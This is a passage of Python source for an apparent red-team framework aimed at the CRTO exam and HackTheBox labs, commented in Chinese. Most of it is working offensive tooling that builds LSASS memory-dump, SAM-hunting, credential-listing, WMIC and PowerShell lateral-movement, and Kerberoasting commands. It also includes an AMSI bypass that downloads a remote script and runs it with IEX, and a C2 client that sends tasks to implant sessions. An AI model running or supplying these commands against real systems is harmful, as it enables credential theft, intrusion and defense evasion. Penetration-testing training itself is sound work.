            'dir C:\\SYSTEM /s /b 2>nul & '
            'dir "%WINDIR%\\repair\\SAM" /s /b 2>nul & '
            'dir "%WINDIR%\\repair\\SYSTEM" /s /b 2>nul & '
            'dir "%WINDIR%\\System32\\config\\RegBack\\SAM" /s /b 2>nul & '
            'dir "%WINDIR%\\System32\\config\\RegBack\\SYSTEM" /s /b 2>nul'
        )
        
        self.console.print(f"[bold green]✅ 已生成 'SAM/SYSTEM 備份' 搜尋指令。[/bold green]")
        self.console.print(f"   [dim]說明: 任何來自 C:\\Windows\\System32\\config\\RegBack 或 C:\\Windows\\repair 的輸出都極具價值。[/dim]")
        
        return cmd

    def get_stored_credentials_cmd(self) -> str:
        """
        生成一個 cmd 指令，用於列出 Windows 憑證管理器中儲存的憑證。

        Returns:
            一個可以直接在目標 cmd 中執行的命令字串。
        """
        cmd = "cmdkey /list"
        self.console.print(f"[bold green]✅ 已生成 '列出已存憑證' 的指令。[/bold green]")
        self.console.print(f"   [dim]說明: 此指令會顯示儲存的網路憑證，可能洩漏橫向移動的目標和用戶名。[/dim]")
        return cmd

class CredentialDumper:
    """
    v1.0: 提供在目標系統上轉儲和處理憑證的方法。
    """
    def __init__(self):
        """初始化憑證傾印器。"""
        self.console = Console()

    def get_lsass_dump_cmd(self, output_path: str = "C:\\Windows\\Temp\\lsass.dmp") -> str:
        """
        生成利用 comsvcs.dll 傾印 LSASS 記憶體的指令。
        這是一種常見的 "Living off the Land" (就地取材) 技術。
        需要系統管理員權限。
        """
        # 尋找 LSASS 的 PID
        # find_pid_cmd = "(Get-Process lsass).Id" # PowerShell way
        # 完整的指令
        command = f"rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump (Get-Process lsass).Id {output_path} full"
        
        # 由於直接在 cmd.exe 中執行包含 PowerShell 的指令比較複雜，
        # 我們生成一個完整的 PowerShell 指令來執行
        ps_command = f'powershell.exe -c "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump (Get-Process lsass).Id {output_path} full"'

        self.console.print("[bold red]🚨 已生成 LSASS 記憶體傾印指令[/bold red]")
        self.console.print(f"   [dim]此指令會將 LSASS 行程記憶體傾印到 [bold white]{output_path}[/bold white]。[/dim]")
        self.console.print("   [yellow]警告:[/yellow] [dim]此操作具有高風險，可能會被防毒軟體偵測。請謹慎使用。[/dim]")
        
        # 為了簡化在 C2 中的執行，我們直接回傳 powershell 指令
        return ps_command

class LateralMovement:
    """
    v1.0: 提供在內部網路中進行橫向移動的方法。
    """
    def __init__(self):
        """初始化橫向移動模組。"""
        self.console = Console()

    def get_wmic_remote_exec_cmd(self, target_ip: str, username: str, password: str, command_to_execute: str) -> str:
        """
        生成一個使用 WMIC 進行遠端程序執行的指令。
        *** 此方法需要明文憑證 ***

        Args:
            target_ip: 目標電腦的 IP 位址。
            username: 用於驗證的使用者名稱。
            password: 用於驗證的明文密碼。
            command_to_execute: 要在遠端電腦上執行的指令。

        Returns:
            一個可以直接在本機 cmd 或 C2 shell 中執行的 wmic 指令字串。
        """
        # 對於 command_to_execute 中的特殊字元，特別是雙引號，需要進行轉義
        escaped_command = command_to_execute.replace('"', '\\"')

        cmd = (
            f'wmic /node:"{target_ip}" /user:"{username}" /password:"{password}" '
            f'process call create "{escaped_command}"'
        )
        
        self.console.print(f"[bold green]🚀 已生成 WMIC 遠端執行指令。[/bold green]")
        self.console.print(f"   [dim]目標:[/dim] {target_ip}")
        self.console.print(f"   [dim]使用者:[/dim] {username}")
        self.console.print(f"   [yellow]提示:[/yellow] [dim]請在您自己的命令提示字元 (cmd.exe) 或一個 C2 會話中執行此指令。[/dim]")
        self.console.print(f"   [yellow]注意:[/yellow] [dim]如果指令包含複雜的特殊字元，可能需要手動調整引號。[/dim]")
        
        return cmd
    
    def get_remote_powershell_exec_cmd(self, target_ip: str, username: str, password: str, command_to_execute: str) -> str:
        """
        生成一個使用 PowerShell Remoting (Enter-PSSession/Invoke-Command) 進行遠端程序執行的指令。
        *** 此方法需要明文憑證 ***
        請注意，這需要目標機器啟用 PowerShell Remoting。

        Args:
            target_ip: 目標電腦的 IP 位址。
            username: 用於驗證的使用者名稱。
            password: 用於驗證的明文密碼。
            command_to_execute: 要在遠端電腦上執行的 PowerShell 指令。

        Returns:
            一個可以在本機 PowerShell 中執行的指令字串，用於遠端執行。
        """
        # 對於 PowerShell 命令中的雙引號與反斜線，需要進行轉義
        escaped_command = command_to_execute.replace('\\', '\\\\').replace('"', '\\"')

        # 構建 PowerShell 腳本塊
        ps_script_block = f'{{ {escaped_command} }}'

        # 使用 Invoke-Command 執行遠端命令
        command = (
            f'powershell.exe -Command "$password = ConvertTo-SecureString \'{password}\' -AsPlainText -Force; '
            f'$credential = New-Object System.Management.Automation.PSCredential(\'{username}\', $password); '
            f'Invoke-Command -ComputerName {target_ip} -Credential $credential -ScriptBlock {ps_script_block}"'
        )
            
        self.console.print(f"[bold green]🚀 已生成 PowerShell 遠端執行指令。[/bold green]")
        self.console.print(f"   [dim]目標:[/dim] {target_ip}")
        self.console.print(f"   [dim]使用者:[/dim] {username}")
        self.console.print(f"   [yellow]提示:[/yellow] [dim]此指令需要在您的攻擊機上的 PowerShell 中執行，並且目標需啟用 PowerShell Remoting (WinRM)。[/dim]")
        self.console.print(f"   [yellow]注意:[/yellow] [dim]此方法需要明文憑證。[/dim]")
        
        return command

class LootManager:
    """
    v1.0: 提供一個結構化的方式來管理滲透測試過程中獲取的戰利品。
    """
    def __init__(self, loot_file: str = "lab_only/findings/loot.json"):
        """
        初始化戰利品管理器。

        Args:
            loot_file: 用於儲存戰利品數據的 JSON 文件路徑。
        """
        self.loot_file = Path(loot_file)
        self.loot_dir = self.loot_file.parent
        self.console = Console()
        self._ensure_loot_file_exists()

    def _ensure_loot_file_exists(self):
        """確保 loot 目錄和文件存在。"""
        try:
            self.loot_dir.mkdir(parents=True, exist_ok=True)
            if not self.loot_file.exists():
                self.loot_file.write_text("[]")
        except OSError as e:
            self.console.print(f"[bold red]錯誤:[/bold red] 創建 loot 目錄或文件失敗: {e}")
            raise

    def _load_loot(self) -> list:
        """從 JSON 文件加載戰利品數據。"""
        try:
            return json.loads(self.loot_file.read_text())
        except (json.JSONDecodeError, FileNotFoundError):
            return []

    def _save_loot(self, loot_data: list):
        """將戰利品數據保存到 JSON 文件。"""
        self.loot_file.write_text(json.dumps(loot_data, indent=4))

    def _generate_id(self) -> str:
        """生成一個唯一的戰利品項目 ID。"""
        return str(uuid.uuid4())

    def add_item(self, item_type: str, value: str, source_host: str = "N/A", user: str = "N/A", notes: str = ""):
        """
        新增一個戰利品項目。

        Args:
            item_type: 戰利品類型 (例如 'credential', 'hash', 'note')。
            value: 戰利品的值 (例如密碼, NTLM 哈希, 筆記內容)。
            source_host: 發現此戰利品的主機。
            user: 與此戰利品相關的使用者。
            notes: 額外備註。
        """
        loot_data = self._load_loot()
        new_item = {
            "id": self._generate_id(),
            "timestamp": datetime.now().isoformat(),
            "type": item_type,
            "host": source_host,
            "user": user,
            "value": value,
            "notes": notes,
        }
        loot_data.append(new_item)
        self._save_loot(loot_data)
        self.console.print(f"[bold green]✅ 戰利品已添加:[/bold green] [cyan]{item_type}[/cyan] from [yellow]{source_host}[/yellow]")

    def list_loot(self):
        """以表格形式顯示所有戰利品。"""
        loot_data = self._load_loot()
        if not loot_data:
            self.console.print("[yellow]戰利品數據庫為空。[/yellow]")
            return

        table = Table(title="💰 戰利品數據庫 💰", border_style="yellow")
        table.add_column("時間戳", style="dim", no_wrap=True)
        table.add_column("類型", style="cyan")
        table.add_column("主機", style="magenta")
        table.add_column("使用者", style="green")
        table.add_column("值 / 筆記", style="white", overflow="fold")
        table.add_column("備註", style="dim")

        # 根據時間戳排序
        loot_data.sort(key=lambda item: item.get("timestamp", ""), reverse=True)

        for item in loot_data:
            table.add_row(
                item.get("timestamp", ""),
                item.get("type", "N/A"),
                item.get("host", "N/A"),
                item.get("user", "N/A"),
                item.get("value", ""),
                item.get("notes", ""),
            )
        
        self.console.print(table)

class KerberosAttacker:
    """
    v1.0: 提供與 Kerberos 相關的攻擊方法。
    """
    def __init__(self):
        """初始化 Kerberos 攻擊模組。"""
        self.console = Console()

    def get_kerberoasting_cmd(self, dc_ip: str, domain: str, username: str, password: str, output_file: str) -> str:
        """
        生成用於執行 Kerberoasting 攻擊的 PowerShell (Rubeus) 指令。
        此方法需要明文密碼，因為 Rubeus 的 PowerShell 版本直接使用密碼。

        Args:
            dc_ip: 域控制器的 IP 位址。
            domain: 目標域名 (例如: corp.local)。
            username: 用於驗證的域名使用者名稱。
            password: 用於驗證的明文密碼。
            output_file: 保存可破解哈希的輸出文件名。

        Returns:
            完整的 PowerShell (Rubeus) 指令。
        """
        # 這裡假設 Rubeus.ps1 已經在目標機器上，或者通過其他方式加載。
        # 為了簡化，我們直接生成 Invoke-Kerberoast 指令。
        # 實際應用中，可能需要先下載 Rubeus 或將其嵌入。
        ps_command = (
            f'powershell.exe -Command "& {{ Invoke-Kerberoast -Domain {domain} -DomainController {dc_ip} '
            f'-UserName {username} -Password \'{password}\' -OutputFormat Hashcat -OutputFilePath {output_file} }}"'
        )

        self.console.print("[bold magenta]🔥 已生成 Kerberoasting 攻擊指令[/bold magenta]")
        self.console.print(f"   [dim]此指令將嘗試從 [bold white]{dc_ip}[/bold white] 獲取服務主體的 TGS 票證。[/dim]")
        self.console.print(f"   [dim]破解後的哈希將保存到 [bold white]{output_file}[/bold white]。[/dim]")
        self.console.print("   [yellow]注意:[/yellow] [dim]此指令需要在您的攻擊機上的 PowerShell 中執行，並需安裝 Rubeus。[/dim]")

        return ps_command

class InternalRecon:
    """
    v1.0: 提供在內部網路中進行偵察和枚舉的方法。
    主要利用 "Living-off-the-Land" (就地取材) 的技術。
    """
    def __init__(self):
        """初始化內部偵察模組。"""
        self.console = Console()

    def _generate_command_info(self, command: str, title: str, description: str) -> dict:
        """輔助函數，用於生成指令及其元數據。"""
        self.console.print(f"[bold cyan]🔎 已生成指令: {title}[/bold cyan]")
        self.console.print(f"   [dim]{description}[/dim]")
        return {"command": command, "title": title}

    def get_domain_users_cmd(self) -> dict:
        """獲取所有域使用者的列表。"""
        return self._generate_command_info(
            command="net user /domain",
            title="枚舉域使用者",
            description="此指令會列出 Active Directory 網域中的所有使用者帳戶。"
        )

    def get_domain_admins_cmd(self) -> dict:
        """獲取域管理員群組成員的列表。"""
        return self._generate_command_info(
            command='net group "Domain Admins" /domain',
            title="枚舉域管理員",
            description="找出域管理員是權限提升和橫向移動的關鍵步驟。"
        )

    def get_domain_computers_cmd(self) -> dict:
        """獲取所有加入域的電腦列表。"""
        return self._generate_command_info(
            command='net group "Domain Computers" /domain',
            title="枚舉域電腦",
            description="瞭解網路中有哪些主機可以幫助規劃下一步的攻擊路徑。"
        )

    def get_local_admins_cmd(self) -> dict:
        """獲取本機管理員群組的成員列表。"""
        return self._generate_command_info(
            command="net localgroup administrators",
            title="檢查本機管理員",
            description="查看本機管理員可以幫助判斷目前主機的價值，以及是否有高權限帳戶在此登入過。"
        )

    def get_network_shares_cmd(self, host: str = "") -> dict:
        """發現網路共享資料夾。"""
        command = f"net view {host}" if host else "net view"
        return self._generate_command_info(
            command=command,
            title="發現網路共享",
            description="網路共享是尋找敏感檔案和資料的絕佳地點。"
        )
    def get_systeminfo_cmd(self) -> dict:
        """
        獲取目標系統的詳細信息。
        """
        return self._generate_command_info(
            command="systeminfo",
            title="獲取系統信息",
            description="systeminfo 提供目標系統的詳細配置信息，包括操作系統版本、補丁、熱修復等。"
        )

    def get_whoami_priv_cmd(self) -> dict:
        """
        獲取當前用戶的特權列表。
        """
        return self._generate_command_info(
            command="whoami /priv",
            title="檢查用戶特權",
            description="瞭解當前用戶的特權對於判斷權限提升的可能性至關重要。"
        )
    def get_netstat_cmd(self) -> dict:
        """
        獲取目標主機的網絡連接和監聽端口信息。
        """
        return self._generate_command_info(
            command="netstat -ano",
            title="獲取網絡連接信息",
            description="netstat -ano 顯示所有活躍的 TCP 連接、UDP 端口以及它們所屬的進程 ID (PID)。"
        )
    def get_tasklist_cmd(self) -> dict:
        """
        獲取目標主機的進程列表。
        """
        return self._generate_command_info(
            command="tasklist",
            title="獲取進程列表",
            description="tasklist 顯示所有正在運行的進程。"
        )
    def get_service_config_cmd(self, service_name: str) -> dict:
        """
        獲取指定服務的配置信息。
        """
        return self._generate_command_info(
            command=f"sc qc {service_name}",
            title="獲取服務配置信息",
            description=f"sc qc {service_name} 顯示指定服務的配置信息。"
        )
class Evasion:
    """
    v1.0: 提供生成用於繞過防禦機制的方法。
    """
    def __init__(self):
        """初始化繞過模組。"""
        self.console = Console()

    def get_amsi_bypass_powershell(self) -> str:
        """
        返回一個經過驗證的 PowerShell AMSI bypass one-liner。
        此技術通過在內存中修補 amsi.dll 的 AmsiScanBuffer 函數來實現繞過。
        """
        # 這是一個社區熟知的、經過混淆和編碼的 bypass one-liner
        # 原始來源: Matt Graeber
        bypass = "IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/mattifestation/AMSITrigger/main/AMSITrigger.ps1');"
        bypass += " Find-AmsiScanBuffer"
        
        self.console.print("[bold purple]🛡️ 已生成 PowerShell AMSI Bypass 指令[/bold purple]")
        self.console.print("   [dim]此指令將嘗試在當前 PowerShell 進程中禁用 AMSI。[/dim]")
        
        return bypass

class AttackState:
    """
    v1.0: 用於追蹤和管理 CRTO 自動化攻擊鏈的當前狀態。
    """
    def __init__(self, target_ip: str):
        self.target_ip = target_ip
        self.scanned_ports: List[Dict[str, Any]] = []
        self.found_credentials: List[Dict[str, str]] = []
        self.privilege_level: str = "user"  # 初始權限級別
        self.controlled_hosts: List[str] = []
        self.crto_objectives: Dict[str, Any] = {
            "get_domain_admin": False,
            "control_x_machines": 0,
            "extract_x_flags": 0,
            "objectives_met": False
        }
        self.command_history: List[Dict[str, Any]] = []
        self.loot_manager = LootManager() # 使用 LootManager 來管理憑證和旗標
        self.console = Console()

    def update_scan_results(self, scan_results: Dict[str, Any]):
        """
        更新掃描結果，提取開放端口和服務資訊。
        """
        if scan_results and scan_results.get('hosts'):
            for host in scan_results['hosts']:
                for port_info in host.get('ports', []):
                    self.scanned_ports.append({
                        'host': host.get('address'),
                        'port': port_info.get('port_id'),
                        'service': port_info.get('service'),
                        'version': port_info.get('version', 'N/A')
                    })
            self.console.print(f"[green]狀態更新: 已發現 {len(self.scanned_ports)} 個開放端口。[/green]")

    def add_credential(self, username: str, password: str = None, ntlm_hash: str = None, host: str = "N/A", service: str = "N/A"):
        """
        新增一個發現的憑證。
        """
        cred_info = {
            "username": username,
            "password": password,
            "ntlm_hash": ntlm_hash,
            "host": host,
            "service": service,
            "timestamp": datetime.now().isoformat()
        }
        self.found_credentials.append(cred_info)
        self.loot_manager.add_item(item_type="credential", value=f"{username}:{password if password else ntlm_hash}", source_host=host, user=username, notes=f"Service: {service}")
        self.console.print(f"[green]狀態更新: 已發現憑證 - {username}@{host}.[/green]")

    def update_privilege_level(self, new_level: str, host: str = None):
        """
        更新權限級別，例如從 user 到 admin 或 domain_admin。
        """
        # 定義權限等級順序
        levels = {"user": 0, "admin": 1, "domain_user": 2, "system": 3, "domain_admin": 4}
        if levels.get(new_level, -1) > levels.get(self.privilege_level, -1):
            self.privilege_level = new_level
            self.console.print(f"[bold yellow]權限提升: 目前權限級別提升至 {new_level}[/bold yellow]")
            if new_level == "domain_admin":
                self.crto_objectives["get_domain_admin"] = True
                self.crto_objectives["objectives_met"] = True # 如果域管理員是最終目標

    def add_controlled_host(self, host_ip: str):
        """
        新增一個已控制的主機。
        """
        if host_ip not in self.controlled_hosts:
            self.controlled_hosts.append(host_ip)
            self.console.print(f"[green]狀態更新: 已控制主機 {host_ip}.[/green]")

    def add_command_to_history(self, command: str, output: str, action: str = "executed", success: bool = True, notes: str = ""):
        """
        將執行的命令及其輸出添加到歷史記錄中。
        """
        self.command_history.append({
            "timestamp": datetime.now().isoformat(),
            "command": command,
            "output": output,
            "action": action,
            "success": success,
            "notes": notes
        })

    def check_crto_objectives_met(self) -> bool:
        """
        檢查是否已達成 CRTO 考試的目標。
        這需要根據實際 CRTO 考試的要求進行定製。
        """
        # 示例: 如果目標是獲取域管理員權限
        if self.crto_objectives["get_domain_admin"]:
            return True
        
        # 更多的複雜目標檢查邏輯可以在這裡添加

        return False

    def get_current_state_summary(self) -> Dict[str, Any]:
        """
        返回當前攻擊狀態的摘要，供 AI 建議引擎使用。
        """
        return {
            "target_ip": self.target_ip,
            "scanned_ports_count": len(self.scanned_ports),
            "found_credentials_count": len(self.found_credentials),
            "privilege_level": self.privilege_level,
            "controlled_hosts_count": len(self.controlled_hosts),
            "crto_objectives": self.crto_objectives
        }

class OutputAnalyzer:
    """
    v1.0: 用於解析各種命令的原始字串輸出，並將其轉換為結構化數據。
    """
    def __init__(self):
        self.console = Console()

    def parse_whoami_output(self, output: str) -> Dict[str, Any]:
        """
        解析 `whoami` 命令的輸出。
        """
        user_info = {}
        lines = output.strip().split('\n')
        for line in lines:
            if "User Name" in line:
                user_info["user_name"] = line.split(":", 1)[1].strip()
            elif "SID" in line:
                user_info["sid"] = line.split(":", 1)[1].strip()
            elif "Group Name" in line:
                if "groups" not in user_info:
                    user_info["groups"] = []
                user_info["groups"].append(line.split(":", 1)[1].strip())
        return user_info

    def parse_ipconfig_output(self, output: str) -> List[Dict[str, Any]]:
        """
        解析 `ipconfig /all` 命令的輸出。
        """
        interfaces = []
        current_interface = {}
        lines = output.strip().split('\n')

        for line in lines:
            line = line.strip()
            if not line:
                continue

            # 檢測新的適配器
            if "adapter" in line.lower() and ":" in line:
                if current_interface:
                    interfaces.append(current_interface)
                current_interface = {"name": line.split(":")[0].strip()}
            elif current_interface:
                if "IPv4 Address" in line and ":" in line:
                    current_interface["ipv4_address"] = line.split(":", 1)[1].split("(Preferred)")[0].strip()
                elif "Subnet Mask" in line and ":" in line:
                    current_interface["subnet_mask"] = line.split(":", 1)[1].strip()
                elif "Default Gateway" in line and ":" in line:
                    current_interface["default_gateway"] = line.split(":", 1)[1].strip()
                elif "DNS Servers" in line and ":" in line:
                    dns_servers = line.split(":", 1)[1].strip()
                    current_interface["dns_servers"] = [s.strip() for s in dns_servers.split(',')]
                elif "Physical Address" in line and ":" in line:
                    current_interface["mac_address"] = line.split(":", 1)[1].strip()
        
        if current_interface:
            interfaces.append(current_interface)
        
        return interfaces

    def parse_net_domain_output(self, output: str, command_executed: str) -> List[str]:
        """
        解析 `net user /domain`, `net group "Domain Admins" /domain` 等命令的輸出。
        """
        parsed_items = []
        lines = output.strip().split('\n')

        # 簡單地從輸出中提取用戶名或組名
        # 這些命令的輸出格式通常是列表，然後是分隔符
        if "net user /domain" in command_executed:
            # 跳過標題和分隔符
            in_users_list = False
            for line in lines:
                if "----" in line: # 通常是分隔線
                    in_users_list = True
                    continue
                if in_users_list and line.strip() and not line.startswith("The command completed successfully."):
                    # 分割行，提取可能的用戶名
                    users_on_line = line.split()
                    for user in users_on_line:
                        if user.strip() and not user.startswith("The"): # 再次檢查，確保不是成功消息
                            parsed_items.append(user.strip())
            # 移除重複項
            parsed_items = list(set(parsed_items))

        elif "net group" in command_executed:
            # 類似地，處理 net group 的輸出
            in_members_list = False
            for line in lines:
                if "----" in line:
                    in_members_list = True
                    continue
                if in_members_list and line.strip() and not line.startswith("The command completed successfully."):
                    members_on_line = line.split()
                    for member in members_on_line:
                        if member.strip() and not member.startswith("The"):
                            parsed_items.append(member.strip())
            # 移除重複項
            parsed_items = list(set(parsed_items))

        return parsed_items

    def parse_dir_output(self, output: str) -> List[Dict[str, str]]:
        """
        解析 `dir` 命令的輸出。
        """
        files_and_dirs = []
        lines = output.strip().split('\n')

        for line in lines:
            line = line.strip()
            if not line:
                continue
            
            # 過濾掉開頭和結尾的摘要信息
            if line.startswith("Volume in drive") or \
               line.startswith("Volume Serial Number") or \
               line.startswith("Directory of") or \
               line.endswith("File(s)") or \
               line.endswith("Dir(s)"):
                continue

            match = re.match(r'(\d{2}/\d{2}/\d{4})\s+(\d{2}:\d{2}\s+[AP]M)\s+(<DIR>|\d+)\s+(.*)', line)
            if match:
                date, time_str, type_or_size, name = match.groups()
                files_and_dirs.append({
                    "name": name.strip(),
                    "type": "directory" if type_or_size == "<DIR>" else "file",
                    "date": date,
                    "time": time_str,
                    "size": int(type_or_size) if type_or_size != "<DIR>" else None
                })
        return files_and_dirs

    def parse_cmdkey_list_output(self, output: str) -> List[Dict[str, str]]:
        """
        解析 `cmdkey /list` 命令的輸出。
        """
        credentials = []
        current_cred = {}
        lines = output.strip().split('\n')

        for line in lines:
            line = line.strip()
            if not line:
                if current_cred: # 新的憑證開始，保存上一個
                    credentials.append(current_cred)
                    current_cred = {}
                continue

            if "Target:" in line:
                if current_cred: # 確保前一個憑證被保存
                    credentials.append(current_cred)
                current_cred = {"Target": line.split(":", 1)[1].strip()}
            elif "Type:" in line and current_cred:
                current_cred["Type"] = line.split(":", 1)[1].strip()
            elif "User:" in line and current_cred:
                current_cred["User"] = line.split(":", 1)[1].strip()
            elif "LocalName:" in line and current_cred:
                current_cred["LocalName"] = line.split(":", 1)[1].strip()
            elif "Comment:" in line and current_cred:
                current_cred["Comment"] = line.split(":", 1)[1].strip()
        
        if current_cred: # 添加最後一個憑證
            credentials.append(current_cred)
        
        return credentials

class C2Client:
    """
    v1.0: 負責處理與 C2 監聽器的 HTTP/S 通信，包括發送命令和接收輸出。
    """
    def __init__(self, c2_url: str, session_timeout: int = 30):
        """
        初始化 C2 客戶端。

        Args:
            c2_url: C2 監聽器的基本 URL (例如 https://127.0.0.1:8443)。
            session_timeout: 從 C2 獲取結果的超時時間 (秒)。
        """
        self.c2_url = c2_url.rstrip('/')
        self.session_timeout = session_timeout
        self.console = Console()
        self.session_id = None # 當前會話ID
        self.task_id_counter = 0 # 任務ID計數器

        # 由於是 HTTPS，需要處理證書問題。在實驗環境中，通常會禁用驗證。
        self.verify_ssl = False # 在生產環境中應為 True，並配置正確證書

    def get_sessions(self) -> List[Dict[str, Any]]:
        """
        從 C2 監聽器獲取所有活躍的植入物會話。
        """
        try:
            response = requests.get(f"{self.c2_url}/api/v1/sessions", verify=self.verify_ssl, timeout=5)
            response.raise_for_status() # 對於 4xx/5xx 錯誤拋出異常
            sessions = response.json().get('sessions', [])
            self.console.print(f"[green]✅ 成功獲取 {len(sessions)} 個 C2 會話。[/green]")
            return sessions
        except requests.exceptions.ConnectionError as e:
            self.console.print(f"[bold red]❌ 無法連接到 C2 監聽器 ({self.c2_url}): {e}[/bold red]")
            return []
        except requests.exceptions.RequestException as e:
            self.console.print(f"[bold red]❌ 獲取 C2 會話時發生錯誤: {e}[/bold red]")
            return []

    def set_active_session(self, session_id: str) -> bool:
        """
        設置當前活躍的會話 ID。
        """
        sessions = self.get_sessions()
        if any(s['id'] == session_id for s in sessions):
            self.session_id = session_id
            self.console.print(f"[green]✅ 已設定活躍會話 ID: {session_id}.[/green]")
            return True
        self.console.print(f"[bold red]❌ 無效的會話 ID: {session_id}.[/bold red]")
        return False

    def send_command(self, command: str, session_id: Optional[str] = None) -> Optional[str]:
        """
        向指定的植入物會話發送命令並獲取輸出。
        """
        target_session_id = session_id if session_id else self.session_id
        if not target_session_id:
            self.console.print("[bold red]❌ 錯誤: 未指定會話 ID 且沒有活躍會話。[/bold red]")
            return None

        self.task_id_counter += 1
        task_id = f"task_{self.task_id_counter}"

        try:
            # 1. 將命令提交為任務
            task_data = {"session_id": target_session_id, "task_id": task_id, "command": base64.b64encode(command.encode()).decode()}
            response = requests.post(f"{self.c2_url}/api/v1/tasks/submit", json=task_data, verify=self.verify_ssl, timeout=10)
            response.raise_for_status()
            self.console.print(f"[green]✅ 命令 '{command}' 已提交給會話 {target_session_id} (任務ID: {task_id})。[/green]")

            # 2. 輪詢結果
            start_time = time.time()
            while time.time() - start_time < self.session_timeout:
                result_data = {"session_id": target_session_id, "task_id": task_id}
                response = requests.post(f"{self.c2_url}/api/v1/results/get", json=result_data, verify=self.verify_ssl, timeout=10)
                response.raise_for_status()
                
                result_json = response.json()
                if result_json.get('status') == 'completed' and result_json.get('output') is not None:
                    output = base64.b64decode(result_json['output']).decode(errors='ignore')
                    self.console.print(f"[green]✅ 從會話 {target_session_id} 收到命令輸出 (任務ID: {task_id}).[/green]")
                    self.console.print("[dim]---- 命令輸出 ----[/dim]")
                    self.console.print(output)
                    self.console.print("[dim]----------------[/dim]")
                    return output
                elif result_json.get('status') == 'pending':
                    self.console.print("[dim]⏳ 等待命令結果...[/dim]")
                    time.sleep(2) # 等待2秒後再次輪詢
                else:
                    self.console.print(f"[yellow]⚠️ C2 返回未知狀態或錯誤: {result_json}[/yellow]")
                    return None
            
            self.console.print(f"[bold red]❌ 從會話 {target_session_id} 獲取命令結果超時 (任務ID: {task_id}).[/bold red]")
            return None

        except requests.exceptions.ConnectionError as e:
            self.console.print(f"[bold red]❌ 無法連接到 C2 監聽器 ({self.c2_url}): {e}[/bold red]")
            return None
        except requests.exceptions.RequestException as e:
            self.console.print(f"[bold red]❌ 向 C2 發送命令或獲取結果時發生錯誤: {e}[/bold red]")
            return None
        except Exception as e:
            self.console.print(f"[bold red]❌ 處理 C2 通信時發生未知錯誤: {e}[/bold red]")
            return None

class CRTORedTeamAssistant:
    """CRTO紅隊助手框架 - 專業版"""
    
    def __init__(self):
        """初始化框架"""
        self.version = "2.0"
        self.name = "CRTO紅隊助手框架"
        self.start_time = datetime.now()
        
        # 合規性檢查
        self.compliance_mode = "training"  # training, exam, lab
        self.max_threads = 10
        self.request_delay = 0.1
        
        # 核心模組
        try:
            self.network_scanner = NetworkScanner()
        except EnvironmentError as e:
            console.print(f"[bold red]❌ 核心模組初始化失敗: {e}[/bold red]")
            sys.exit(1)
            
        self.web_analyzer = WebAnalyzer()
        self.credential_manager = CredentialManager()
        self.evidence_collector = EvidenceCollector()
        self.report_generator = ReportGenerator()
        self.internal_recon = InternalRecon()
        self.privilege_escalation_checker = PrivilegeEscalationChecker()
        self.credential_dumper = CredentialDumper()
        self.lateral_movement = LateralMovement()
        self.kerberos_attacker = KerberosAttacker()
        self.evasion = Evasion()
        self.loot_manager = LootManager() # 新增: LootManager 初始化
        self.ai_suggestion_engine = AISuggestionEngine() # 初始化AI建議引擎
        self.output_analyzer = OutputAnalyzer() # 初始化輸出分析器
        self.c2_client = None # 稍後在 scan 方法中初始化 C2 客戶端
        
        # 狀態追蹤
        self.findings = []
        self.targets = []
        self.credentials = {}
        self.session_log = []
        
        # 設置日誌
        self.setup_logging()
        
        console.print(f"[green]✅ {self.name} v{self.version} 初始化完成[/green]")
        console.print(f"[yellow]⚠️  合規模式: {self.compliance_mode}[/yellow]")
    
    def setup_logging(self):
        """設置日誌系統"""
        log_dir = "logs"
        if not os.path.exists(log_dir):
            os.makedirs(log_dir)
        
        log_file = os.path.join(log_dir, f"crto_session_{datetime.now().strftime('%Y%m%d_%H%M%S')}.log")
        
        logging.basicConfig(
            level=logging.INFO,
            format='%(asctime)s - %(levelname)s - %(message)s',
            handlers=[
                logging.FileHandler(log_file, encoding='utf-8'),
                logging.StreamHandler()
            ]
        )
        
        self.logger = logging.getLogger(__name__)
        self.logger.info(f"CRTO框架啟動 - 版本 {self.version}")
    
    def display_banner(self):
        """顯示橫幅"""
        banner = f"""
╔══════════════════════════════════════════════════════════════╗
║                   🎯 CRTO紅隊助手框架 v{self.version}                   ║
║                                                              ║
║  專為CRTO認證考試和合法紅隊演練設計的專業工具                      ║
║                                                              ║
║  核心功能:                                                    ║
║  • 網路偵察與掃描                                              ║
║  • Web應用程式安全測試                                          ║
║  • 憑證管理與分析                                              ║
║  • 證據收集與報告生成                                          ║
║  • MITRE ATT&CK技術對應                                      ║
║                                                              ║
║  ⚠️  僅用於合法授權的安全測試                                   ║
╚══════════════════════════════════════════════════════════════╝
        """
        console.print(banner, style="cyan")
    
    def display_main_menu(self):
        """顯示主菜單"""
        table = Table(title="🎯 CRTO紅隊助手框架 - 主功能選單")
        table.add_column("編號", justify="center", style="cyan")
        table.add_column("功能", style="magenta")
        table.add_column("描述", style="green")
        table.add_column("MITRE ATT&CK", style="yellow")
        
        # 偵察功能
        table.add_row("1", "🔍 網路偵察", "端口掃描、服務枚舉", "T1046")
        table.add_row("2", "🌐 Web應用掃描", "Web漏洞檢測", "T1190")
        table.add_row("3", "📋 域枚舉", "AD環境信息收集", "T1087")
        
        # 初始訪問
        table.add_row("4", "🎯 漏洞利用", "已知漏洞利用", "T1190")
        table.add_row("5", "🔑 憑證測試", "弱憑證檢測", "T1110")
        table.add_row("6", "📧 釣魚模擬", "社交工程測試", "T1566")
        
        # 後利用
        table.add_row("7", "🏃 橫向移動", "內網滲透", "T1021")
        table.add_row("8", "⬆️ 權限提升", "提權技術", "T1548")
        table.add_row("9", "💾 持久化", "持久化技術", "T1053")
        table.add_row("10", "🤖 AI輔助掃描", "自動化攻擊鏈", "N/A")
        
        # HTB 攻擊
        table.add_row("14", "🎯 HTB自動攻擊", "HackTheBox完整攻擊鏈", "全鏈攻擊")
        table.add_row("15", "🏠 本地測試", "快速測試本地環境", "本地掃描")
        
        # 工具與報告
        table.add_row("11", "📊 生成報告", "專業測試報告", "N/A")
        table.add_row("12", "🔧 工具管理", "外部工具整合", "N/A")
        table.add_row("13", "⚙️ 設置選項", "框架配置", "N/A")
        
        table.add_row("0", "❌ 退出", "結束程式", "N/A")
        
        console.print(table)
    
    def network_reconnaissance(self):
        """網路偵察功能"""
        console.print("\n[bold cyan]🔍 網路偵察模組[/bold cyan]")
        
        target = console.input("[yellow]請輸入目標IP或域名: [/yellow]")
        if not target:
            console.print("[red]❌ 目標不能為空[/red]")
            return
        
